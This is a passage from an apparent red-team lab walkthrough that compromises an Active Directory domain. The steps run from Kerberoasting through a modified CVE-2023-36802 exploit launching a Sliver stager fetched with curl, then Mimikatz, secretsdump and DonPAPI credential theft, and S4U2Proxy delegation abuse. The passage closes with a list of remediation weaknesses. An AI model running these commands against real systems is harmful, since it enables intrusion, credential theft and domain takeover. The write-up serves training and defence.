[*] Starting kerberoast attacks
[*] Fetching usernames from Active Directory with LDAP
[+] Printing hash for (ryo.kato)
$krb5tgs$23$*ryo.kato$TOKYO.LOCAL$tokyo.local/ryo.kato*$d6b850a58524052343c39619f8eb5f19$...
```

[![](/assets/img/posts/walkthrough/Ronin66/Nakasendo/37.png)](https://r00tven0m.github.io/)

*Figure 37: targetedKerberoast setting a fake SPN on ryo.kato and immediately retrieving the Kerberos TGS hash for offline cracking.*

We cracked the hash offline using **hashcat** with the RC4 encryption mode (13100):

```bash
hashcat -m 13100 hash.ryo.kato /usr/share/seclists/Passwords/rockyou.txt --show
$krb5tgs$23$*ryo.kato$TOKYO.LOCAL$...:volleyball#7
```

[![](/assets/img/posts/walkthrough/Ronin66/Nakasendo/38.png)](https://r00tven0m.github.io/)

*Figure 38: hashcat cracking the ryo.kato Kerberos TGS hash, recovering the plaintext password volleyball#7.*

**`ryo.kato`'s** password cracked to: **`volleyball#7`**.

## TLEGACY - WinRM Access and Privilege Escalation

### Initial Access via WinRM

We verified the credentials and confirmed WinRM access to TLEGACY (10.0.0.175):

```bash
netexec winrm 10.0.0.175 -u ryo.kato -p 'volleyball#7'
WINRM  10.0.0.175  5985  TLEGACY  [+] tokyo.local\ryo.kato:volleyball#7 (Pwn3d!)
```

[![](/assets/img/posts/walkthrough/Ronin66/Nakasendo/39.png)](https://r00tven0m.github.io/)

*Figure 39: NetExec confirming ryo.kato has WinRM access to TLEGACY (10.0.0.175) with Pwn3d! status.*

We established an interactive Evil-WinRM session on TLEGACY and confirmed our identity and privilege level:

[![](/assets/img/posts/walkthrough/Ronin66/Nakasendo/40.png)](https://r00tven0m.github.io/)

*Figure 40: Evil-WinRM shell on TLEGACY as tokyo\ryo.kato - whoami /priv shows no exploitable privileges at this level.*

As `ryo.kato`, we have no elevated privileges - no `SeImpersonatePrivilege`, no `SeDebugPrivilege`. We need a local privilege escalation exploit to reach SYSTEM.

### Stager Deployment on TLEGACY

Before exploiting the LPE vulnerability, we staged the Sliver beacon payload on TLEGACY from the Evil-WinRM session:

```bash
*Evil-WinRM* PS C:\windows\tasks> curl 10.0.0.66:8001/stager.exe -o c:\windows\tasks\googlev3.exe
*Evil-WinRM* PS C:\windows\tasks> dir
```

[![](/assets/img/posts/walkthrough/Ronin66/Nakasendo/41.png)](https://r00tven0m.github.io/)

*Figure 41: Downloading the Sliver stager (googlev3.exe, 700 KB) from the internal HTTP server to TLEGACY's C:\Windows\Tasks directory via Evil-WinRM.*

The stager `googlev3.exe` (700,474 bytes) was successfully placed on the target, ready to be triggered by the privilege escalation exploit.

### CVE-2023-36802 - Microsoft Streaming Service Proxy LPE

TLEGACY runs Windows 10 build 19041–19045, which is vulnerable to **CVE-2023-36802** - a local privilege escalation vulnerability in the **Microsoft Streaming Service Proxy** (`ksthunk.sys`). The vulnerability involves a kernel memory corruption issue that allows an unprivileged user to gain SYSTEM-level code execution.

We compiled a public proof-of-concept exploit on a local Windows VM and modified the source code to call our stager as the final payload:

```c
// Inserted into the exploit's post-escalation execution block:
system("C:\\Windows\\tasks\\googlev3.exe");
```

[![](/assets/img/posts/walkthrough/Ronin66/Nakasendo/42.png)](https://r00tven0m.github.io/)

*Figure 42: Visual Studio compiling the modified CVE-2023-36802 exploit - the payload calls system() to execute googlev3.exe as SYSTEM after privilege escalation.*

The compiled exploit was served via our HTTP server and downloaded to TLEGACY as `google_patch.exe` to maintain operational cover:

```bash
*Evil-WinRM* PS C:\windows\tasks> curl 10.0.0.66:8001/CVE-2023-36802.exe -o c:\windows\tasks\google_patch.exe
*Evil-WinRM* PS C:\windows\tasks> .\google_patch.exe
```

[![](/assets/img/posts/walkthrough/Ronin66/Nakasendo/43.png)](https://r00tven0m.github.io/)

*Figure 43: Evil-WinRM session downloading the compiled CVE-2023-36802 exploit (google\_patch.exe) and executing it on TLEGACY.*

[![](/assets/img/posts/walkthrough/Ronin66/Nakasendo/44.png)](https://r00tven0m.github.io/)

*Figure 44: Python HTTP server logs confirming TLEGACY fetched both the exploit binary and shellc.bin beacon shellcode - indicating successful SYSTEM-level execution.*

The exploit triggered, elevated privileges to SYSTEM, executed `googlev3.exe`, which loaded the beacon shellcode and called back to our Sliver mTLS listener. A new **CRUEL\_CANON** beacon checked in from TLEGACY as **`TOKYO\TLEGACY$`** (Windows 10 build 19045):

[![](/assets/img/posts/walkthrough/Ronin66/Nakasendo/45.png)](https://r00tven0m.github.io/)

*Figure 45: Sliver C2 receiving the new CRUEL\_CANON beacon from TLEGACY as TOKYO\TLEGACY$ (SYSTEM), confirming successful CVE-2023-36802 exploitation.*

We now have SYSTEM access on TLEGACY.

### Post-Exploitation - TLEGACY Credential Harvest

With SYSTEM-level access, we ran Mimikatz through the Sliver session to dump credentials:

```bash
mimikatz "privilege::debug" "sekurlsa::logonpasswords" "exit"
```

The output included the TLEGACY machine account's Kerberos plaintext password stored in memory:

```
Authentication Id : 0 ; 53039 (00000000:0000cf2f)
Session           : Interactive from 1
User Name         : DWM-1
Domain            : Window Manager
        msv :
         * Username : TLEGACY$
         * Domain   : TOKYO
         * NTLM     : e9afa296a63851c6739b3176a826bcd7
        kerberos :
         * Username : TLEGACY$
         * Domain   : tokyo.local
         * Password : .!W9E.wZ6kD7%\ZdW95$Cr`]^@*Q5S0M-m04Kl&O7BJ\)de#u9?o_WmiGNG\JN3NA6pvY0J=d3YR8!9hkUqN=L0JE_TjW$mlaXjYvzuGVq4hb1dJ:[,;htN3
```

[![](/assets/img/posts/walkthrough/Ronin66/Nakasendo/46.png)](https://r00tven0m.github.io/)

*Figure 46: Mimikatz on TLEGACY recovering the TLEGACY$ machine account NTLM hash and plaintext Kerberos password from LSASS.*

The **TLEGACY$ machine account NTLM hash** is `e9afa296a63851c6739b3176a826bcd7`.

We also ran `hashdump` to recover local account hashes:

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:22a81ac77e32538f495854b0a685e77e:::::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::::
```

[![](/assets/img/posts/walkthrough/Ronin66/Nakasendo/47.png)](https://r00tven0m.github.io/)

*Figure 47: hashdump on TLEGACY recovering local Administrator NTLM hash 22a81ac77e32538f495854b0a685e77e.*

## Constrained Delegation Abuse - TSERVER02

### Discovering the Delegation Configuration

We used **impacket-findDelegation** to query the domain for any accounts with Kerberos delegation configured:

```bash
impacket-findDelegation tokyo.local/hiro.kobayashi:'Thisisdifferent03#'
```

```
AccountName  AccountType  DelegationType                      DelegationRightsTo          SPN Exists
-----------  -----------  ----------------------------------  --------------------------  ----------
DC01$        Computer     Unconstrained                       N/A                         Yes
TLEGACY$     Computer     Constrained w/ Protocol Transition  cifs/TSERVER02.tokyo.local  No
TLEGACY$     Computer     Constrained w/ Protocol Transition  cifs/TSERVER02              No
```

[![](/assets/img/posts/walkthrough/Ronin66/Nakasendo/48.png)](https://r00tven0m.github.io/)

*Figure 48: impacket-findDelegation revealing that TLEGACY$ has Constrained Delegation with Protocol Transition to cifs/TSERVER02.tokyo.local.*

[![](/assets/img/posts/walkthrough/Ronin66/Nakasendo/49.png)](https://r00tven0m.github.io/)

*Figure 49: BloodHound graph confirming the AllowedToDelegate edge from TLEGACY.TOKYO.LOCAL to TSERVER02.TOKYO.LOCAL.*

**`TLEGACY$`** is configured with **Constrained Delegation with Protocol Transition** (also known as S4U2Self + S4U2Proxy). This configuration allows TLEGACY to:
1. Request a Kerberos TGS on behalf of **any user** (including domain Administrator) for itself - without that user's password (S4U2Self)
2. Present that ticket to then request a service ticket for the delegated service (`cifs/TSERVER02.tokyo.local`) as that user (S4U2Proxy)

This effectively allows us to impersonate the domain **Administrator** when accessing CIFS (SMB) on TSERVER02, using nothing but the TLEGACY$ machine account credentials.

### Executing the S4U2Proxy Attack Chain

We executed the full S4U2Self + S4U2Proxy delegation chain using Impacket:

```bash
# Step 1: Obtain a TGT for TLEGACY$
impacket-getTGT -hashes :e9afa296a63851c6739b3176a826bcd7 tokyo.local/TLEGACY$
[*] Saving ticket in TLEGACY$.ccache

# Step 2: Use S4U2Self+S4U2Proxy to impersonate Administrator on cifs/TSERVER02
KRB5CCNAME=TLEGACY\$.ccache impacket-getST \
  -spn cifs/TSERVER02.tokyo.local \
  -impersonate Administrator \
  -k -no-pass \
  tokyo.local/TLEGACY$
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@cifs_TSERVER02.tokyo.local@TOKYO.LOCAL.ccache

# Step 3: Dump TSERVER02 secrets using the impersonated Administrator ticket
KRB5CCNAME=Administrator@cifs_TSERVER02.tokyo.local@TOKYO.LOCAL.ccache \
  impacket-secretsdump -k TSERVER02.tokyo.local
```

The dump returned all local SAM hashes, cached domain logon information, and LSA secrets from TSERVER02:

```
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:c843de40e27391d15feeb4058f22b8ad:::
[*] Dumping cached domain logon information (domain/username:hash)
TOKYO.LOCAL/neji.yamato:$DCC2$10240#neji.yamato#4a42aa03f4f40f69218fa8e66c3325fc: (2026-06-11 08:52:14+00:00)
[*] Dumping LSA Secrets
TOKYO\TSERVER02$:aes256-cts-hmac-sha1-96:a12d94d9e1c471aa7240ee2c828cac3b52a0910ded9ad6a391ec0b8b33e90548
TOKYO\TSERVER02$:aad3b435b51404eeaad3b435b51404ee:204b0a2db2e717696ebfda34cfc3ce22:::
```

[![](/assets/img/posts/walkthrough/Ronin66/Nakasendo/50.png)](https://r00tven0m.github.io/)

*Figure 50: impacket-secretsdump on TSERVER02 via S4U2Proxy impersonation - revealing local Administrator NTLM hash and a cached DCC2 hash for neji.yamato.*

Notable findings:
- **TSERVER02 local Administrator NTLM**: `c843de40e27391d15feeb4058f22b8ad`
- **Cached logon for `neji.yamato`** (DCC2 hash - indicates interactive logon on TSERVER02)

### DonPAPI on TSERVER02 - Credential Manager

We ran DonPAPI against TSERVER02 (10.0.0.154) using the local Administrator hash to extract DPAPI-protected credentials:

```bash
DonPAPI collect -t 10.0.0.154 -u administrator \
  -H :c843de40e27391d15feeb4058f22b8ad -c All
```

```
[10.0.0.154] [$] [CredMan] [SYSTEM] Domain:batch=TaskScheduler:Task:{582AD151-8BF9-4FAC-A1F5-2D88C8A0CB9F} - TOKYO\neji.yamato:ImpossibileJappone12#
```

[![](/assets/img/posts/walkthrough/Ronin66/Nakasendo/51.png)](https://r00tven0m.github.io/)

*Figure 51: DonPAPI recovering TOKYO\neji.yamato:ImpossibileJappone12# from a TaskScheduler DPAPI credential vault on TSERVER02.*

[![](/assets/img/posts/walkthrough/Ronin66/Nakasendo/52.png)](https://r00tven0m.github.io/)

*Figure 52: DonPAPI collection summary on TSERVER02 showing successful credential harvesting.*

Another scheduled task is storing domain credentials in DPAPI-protected vault entries - the same pattern as TSERVER01. This reveals: **`TOKYO\neji.yamato:ImpossibileJappone12#`**.

---

# Domain Compromise

## WinRM Access to DC01 as neji.yamato

With `neji.yamato:ImpossibileJappone12#`, we attempted to authenticate to **DC01** (`10.0.0.100`) via Evil-WinRM:

```bash
evil-winrm -i 10.0.0.100 -u neji.yamato -p 'ImpossibileJappone12#'
```

```
Evil-WinRM shell v3.9
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\neji.yamato\Documents>
```

The connection succeeded. `neji.yamato` has WinRM access to the **Domain Controller**. We read the final flag:

```powershell
*Evil-WinRM* PS C:\Users\neji.yamato\Documents> type c:\users\administrator\desktop\root.txt
```

[![](/assets/img/posts/walkthrough/Ronin66/Nakasendo/53.png)](https://r00tven0m.github.io/)

*Figure 53: Evil-WinRM authenticated to DC01 (10.0.0.100) as neji.yamato, reading the root.txt flag from the Domain Administrator's desktop.*

---

# Conclusion

The Nakasendo lab demonstrates a realistic multi-stage Red Team attack chain with a clear progression from external access to full domain compromise. The attack exploited several compounding weaknesses across the environment:

## Complete Attack Chain

| Stage | Action | Outcome |
|-------|--------|---------|
| 1 | Discord ZIP archive cracked with rockyou.txt | Credentials recovered from RDM file |
| 2 | apache\_admin → Tomcat Manager → WAR file deployment | Shell as LOCAL SERVICE on WEB-DMZ |
| 3 | EfsPotato (SeImpersonatePrivilege) | SYSTEM on WEB-DMZ |
| 4 | hashdump → local Admin NTLM | Reusable hash for lateral movement |
| 5 | Ligolo-ng tunnel through dual-homed WEB-DMZ | Access to 10.0.0.0/24 internal network |
| 6 | Pass-the-Hash spray | Admin on TSERVER01 |
| 7 | LSA dump + DonPAPI on TSERVER01 | hiro.kobayashi:Thisisdifferent03# |
| 8 | BloodHound AD enum | TSERVER01 WriteDacl over DISABLE\_WINDOWS\_DEFENDER GPO |
| 9 | pyGPOAbuse → malicious scheduled task | SYSTEM (TFILE01$) on TFILE01 (10.0.0.172, Server 2016) |
| 10 | Mimikatz on TFILE01 | masato.watanabe NTLM → cracked to ImpossibileJappone09# |
| 11 | BloodHound: masato.watanabe WriteSPN → ryo.kato | Targeted Kerberoasting → volleyball#7 |
| 12 | WinRM as ryo.kato → CVE-2023-36802 | SYSTEM on TLEGACY |
| 13 | TLEGACY$ machine account → Constrained Delegation | S4U2Proxy impersonates Admin on TSERVER02 |
| 14 | secretsdump TSERVER02 + DonPAPI | neji.yamato:ImpossibileJappone12# |
| 15 | WinRM to DC01 as neji.yamato | Root flag - Domain Controller compromised |

## Key Security Weaknesses

1. **Sensitive credentials stored in an encrypted archive** distributed via chat. A single password crack exposed domain-level credentials including the plaintext Domain Administrator password.

2. **Apache Tomcat Manager exposed with weak credentials** (`Admin123apache123!`). The Manager interface should never be exposed without strict IP-based access controls and strong, unique credentials.

3. **Local Administrator password reuse** across multiple machines allowed a single compromised hash to spread laterally without further exploitation.

4. **SeImpersonatePrivilege on the Tomcat service account** enabled immediate privilege escalation from LOW SERVICE to SYSTEM using EfsPotato.

5. **GPO write permissions on a sensitive GPO held by a machine account** (`TSERVER01$`). Computer accounts should not hold write permissions over Group Policy Objects.

6. **Domain credentials stored in TaskScheduler DPAPI vaults** on multiple machines (TSERVER01, TSERVER02). Scheduled tasks should use Managed Service Accounts (MSA/gMSA) rather than storing domain user passwords.

7. **CVE-2023-36802 unpatched** on TLEGACY, allowing an unprivileged domain user to escalate to SYSTEM via a kernel-level vulnerability.

8. **Constrained Delegation with Protocol Transition** configured on TLEGACY targeting TSERVER02 allowed complete impersonation of any domain user, including the Administrator, against that server's CIFS service.

---

## Notes and Issues

**Missing detail - masato.watanabe password cracking:** The notes state the password `ImpossibileJappone09#` was "recovered earlier" but no screenshot or command demonstrating the offline cracking of masato.watanabe's NTLM hash (`774d331b175fdbeeaa91510eda87f063`) was included. This cracking step is implicit in the attack chain.

**Two machines pwned in Pass-the-Hash spray:** The spray returned Pwn3d! on TSERVER01 (10.0.0.150) and WEB-DMZ (10.0.0.66, the source machine). Only TSERVER01 was used for further credential harvesting since WEB-DMZ was already under our control.

**CVE-2023-36802 technical details:** While screenshots confirm the exploit was compiled and executed successfully, the specific vulnerability mechanism (kernel pool corruption in `ksthunk.sys`) was not described in the original notes. The walkthrough uses the publicly documented CVE details.
